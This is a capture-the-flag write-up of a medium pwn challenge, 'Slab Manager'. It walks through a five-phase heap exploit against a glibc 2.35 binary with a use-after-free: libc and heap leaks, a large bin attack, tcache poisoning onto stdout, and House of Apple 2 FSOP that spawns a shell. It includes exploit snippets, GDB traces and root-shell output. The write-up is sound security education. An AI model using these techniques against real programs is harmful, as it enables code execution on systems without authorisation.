# Slab Manager

**Snyk Fetch the Flag 2026** | PWN | Medium

## Overview

Menu-driven heap manager — create, read, write, delete slabs (sizes 0x500-0x1000). Ubuntu 22.04, glibc 2.35. Rated Medium by the author, though with a 5-phase heap exploit chain involving House of Apple 2, this felt closer to Hard in practice.

```
$ checksec chall
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```

Full RELRO kills GOT overwrites. No PIE gives fixed addresses for globals.

## Reversing

Listing functions with radare2:

```
$ r2 -q -c 'aaa; afl' chall
0x0040150d    9 277   sym.readSlab
0x00401737    8 207   sym.deleteSlab
0x00401391   13 380   sym.createSlab
0x00401622   10 277   sym.writeSlab
0x00401806   10 211   main
0x004012d6    1 101   sym.setup
```

Two global arrays manage 16 slabs at fixed addresses (no PIE):

```c
void *slabs[16];    // 0x404060
uint32_t sizes[16]; // 0x404000
```

Disassembling `deleteSlab` with objdump shows the bug — `free()` without nulling the pointer:

```
$ objdump -d chall | grep -A20 '<deleteSlab>'
  ...
  4017d6: mov    0x404060(,%rax,8),%rax   ; load slabs[idx]
  4017de: mov    %rax,%rdi
  4017e1: call   401110 <free@plt>         ; free(slabs[idx])
  4017e6: mov    $0x40229b,%edi            ; "Slab deleted successfully."
  4017eb: call   401140 <puts@plt>
  ...                                      ; NO "mov $0x0, slabs[idx]" anywhere
```

After `free()`, `slabs[idx]` is **dangling**. `readSlab` and `writeSlab` still work on it — classic **Use-After-Free**.

The binary also uses `_exit()` (not `exit()`), so we can't trigger FSOP through exit handlers. Our trigger must be `puts()` during normal operation.

> For background on glibc heap internals and FILE stream exploitation, see my earlier post on the topic: [zonaincognita.com/posts/39](https://www.zonaincognita.com/posts/39)

## Exploit Chain

5 phases: libc leak, heap leak, large bin attack, tcache poison, House of Apple 2 FSOP.

### Phase 1 — Libc Leak

Free a chunk into the unsorted bin, UAF read its `fd` pointer. Single-entry unsorted bin has `fd` pointing to `main_arena.bins[0]` at a known offset from libc base.

```python
create(io, 0, 0x510)   # A
create(io, 1, 0x500)   # barrier
delete(io, 0)           # A → unsorted bin, slabs[0] still valid
data = read_slab(io, 0) # UAF read
libc_base = u64(data[:8]) - 0x21ace0
```

In GDB we can verify:

```
gef> x/2gx <chunk_A_userdata>
0x5555556052a0: 0x00007ffff7e1ace0  0x00007ffff7e1ace0   ← fd/bk = unsorted_bin
gef> p/x 0x00007ffff7e1ace0 - 0x21ace0
$1 = 0x7ffff7c00000                                      ← libc base ✓
```

### Phase 2 — Heap Leak + Large Bin Setup

Create two chunks of *different sizes* in the same large bin range (0x500-0x5F0). Free both to unsorted bin, UAF read to get heap address. Then trigger sorting into the large bin:

```python
create(io, 3, 0x520)   # C (0x530 chunk, larger)
create(io, 5, 0x510)   # E (0x520 chunk, smaller, same bin range)
# ... free C and A, read A->fd to get C's address ...
create(io, 7, 0x510)   # malloc traverses unsorted: A returned, C sorted into large bin
```

### Phase 3 — Large Bin Attack on `mp_.tcache_bins`

In glibc 2.35, when a *smallest* chunk is inserted into a large bin ("Path A"), the `bk_nextsize` chain has **no security checks**:

```c
// glibc malloc.c — unchecked write
victim->bk_nextsize->fd_nextsize = victim;  // *(bk_nextsize + 0x20) = victim
```

We corrupt C's `bk_nextsize` via UAF write to `mp_.tcache_bins - 0x20`, then trigger E's insertion:

```python
target = mp_tcache_bins - 0x20
payload = p64(c_fd) + p64(c_bk) + p64(c_fd_ns) + p64(target)
write_slab(io, 3, payload)  # UAF write
delete(io, 5)               # E → unsorted
create(io, 8, 0x600)        # E sorted into large bin → mp_.tcache_bins = E
```

`mp_.tcache_bins` is now a heap address (~millions). Tcache accepts **any** chunk size.

### Phase 4 — Tcache Poisoning → stdout

Free two 0x520 chunks into tcache bin 80, corrupt the head's `next` pointer (with safe-linking encoding) to `stdout - 0x20`:

```python
# safe-linking: encoded = (chunk_addr >> 12) ^ target
encoded = (chunk_a_ud >> 12) ^ (stdout_addr - 0x20)
poison = p64(encoded) + p64(0)        # next + key
poison = poison.ljust(0x70, b'\x00')
poison += p64(chunk_a_ud)             # preserve entries[80] (see below)
write_slab(io, 2, poison)

create(io, 10, 0x510)  # pops A
create(io, 11, 0x510)  # pops stdout-0x20 — we control stdout now
```

**Why `stdout - 0x20`?** `tcache_get()` writes zero at `returned_ptr + 0x08`. Targeting stdout directly would corrupt `_IO_read_ptr` and crash the next `puts()`.

**Why preserve offset 0x70?** When `mp_.tcache_bins` is inflated, `entries[80]` overflows into chunk A's data at that offset. Zeroing it causes SIGSEGV in `tcache_get`.

### Phase 5 — House of Apple 2 FSOP

Write fake `_IO_wide_data` + wide vtable into chunk A, then overwrite stdout's FILE struct:

| Field | Value | Why |
|-------|-------|-----|
| `_flags` | `0x68732020` (`"  sh"`) | `system(fp)` executes `sh` |
| `_IO_write_ptr` | 1 | > `_IO_write_base` (0), triggers overflow path |
| `_wide_data` | heap addr | our fake wide_data in chunk A |
| `_mode` | **0** | critical — see below |
| `vtable` | `_IO_wfile_jumps` | redirects to wide file ops |

The FSOP chain when `puts()` fires:

```
puts() → _IO_sputn → _IO_wfile_xsputn → _IO_wfile_overflow
  → _IO_wdoallocbuf → _wide_vtable->__doallocate(fp) → system("  sh")
```

We can trace this in GDB by setting a breakpoint on `_IO_wdoallocbuf`:

```
gef> b *(_IO_wdoallocbuf)
gef> c
Breakpoint hit at _IO_wdoallocbuf+0x24:
   0x83b94: mov rax, [rax+0xe0]    ; rax = _wide_data->_wide_vtable
   0x83b9b: call [rax+0x68]        ; __doallocate(fp) → system(fp)
gef> x/s $rdi
0x7ffff7e1b780: "  sh"              ; fp->_flags = "  sh" → system("  sh") → shell
```

**Critical:** We also read and preserve BSS globals after stdout (`stderr`, `stdout`, `stdin` pointers at stdout+0xe0..+0xf8). Without this, `system()` crashes.

## The `_mode` Trap

Many House of Apple 2 writeups set `_mode = 1` ("wide orientation"). This works for FSOP via `exit()` but **silently fails** for `puts()`:

```c
// glibc _IO_puts()
if (_IO_vtable_offset(fp) != 0 || _IO_fwide(fp, -1) == -1)
    _IO_sputn(fp, str, len);  // only called if TRUE
```

- `_mode = 1` → `_IO_fwide` returns 1 → condition FALSE → `_IO_sputn` **skipped**
- `_mode = 0` → `_IO_fwide` sets -1, returns -1 → condition TRUE → chain fires

No crash, no error — binary just continues to the next menu iteration. We diagnosed this with `strace`: no `fork()`/`clone()` syscalls meant `system()` was never reached.

## Result

```
$ python3 solve_slab.py
[+] Libc base: 0x7fef41dde000
[*] Phase 3: Large bin attack...
[+] mp_.tcache_bins overwritten
[*] Phase 4: Tcache poisoning...
[+] Got allocation at stdout-0x20
[*] Phase 5: House of Apple 2 FSOP...
[+] Next puts() triggers system('  sh')
$ id
uid=0(root) gid=0(root) groups=0(root)
$ cat /home/ctf/flag.txt
flag{L4rg3_514b_t0_th3_w1n!!!}
```

## Files

- [`solve_slab.py`](solve_slab.py) — full exploit
- [`chall`](chall) — challenge binary
- [`Dockerfile`](Dockerfile) — Docker environment
